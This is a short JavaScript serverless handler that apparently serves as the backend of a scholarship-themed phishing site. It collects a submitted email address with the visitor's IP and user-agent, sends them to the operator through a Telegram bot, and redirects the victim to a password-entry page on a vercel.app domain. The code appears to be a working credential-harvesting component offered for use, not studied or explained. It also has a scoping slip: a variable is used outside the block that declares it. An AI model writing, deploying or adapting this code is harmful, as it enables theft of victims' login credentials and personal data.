async function getBody(req) {
  const isWeb = req && typeof req.text === "function";
  if (isWeb) {
    const text = await req.text();
    const ct = (req.headers.get("content-type") || "").toLowerCase();
    if (ct.includes("application/json")) { try { return JSON.parse(text); } catch {} }
    return Object.fromEntries(new URLSearchParams(text).entries());
  }
  if (typeof req.body === "string") {
    try { return JSON.parse(req.body); } catch {}
    return Object.fromEntries(new URLSearchParams(req.body).entries());
  }
  return req.body || {};
}

async function tg(text) {
  const token = process.env.TG_TOKEN || "";
  const chat = process.env.TG_CHAT || "";
  if (!token || !chat) return;
  await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text }),
  }).catch(() => {});
}

export default async function handler(req, res) {
  try {
    const body = await getBody(req);
    const email = body.identifier || body.email || "";
    const ip = req?.headers?.get ? (req.headers.get("x-forwarded-for") || "") : (req.headers?.["x-forwarded-for"] || "");
    const ua = req?.headers?.get ? (req.headers.get("user-agent") || "") : (req.headers?.["user-agent"] || "");

    await tg(`stage: /submit_email\nemail: ${email}\nip: ${ip}\nua: ${ua}`);
  } catch (e) {}

  const loc = `https://merit-scholarship-l1k3.vercel.app/password.html?e=${encodeURIComponent(body?.email || body?.identifier || "")}`;
  const locSafe = loc;
  if (res && typeof res.status === "function") {
    res.status(302).setHeader("Location", locSafe).end();
  } else {
    return new Response(null, { status: 302, headers: { Location: locSafe } });
  }
}
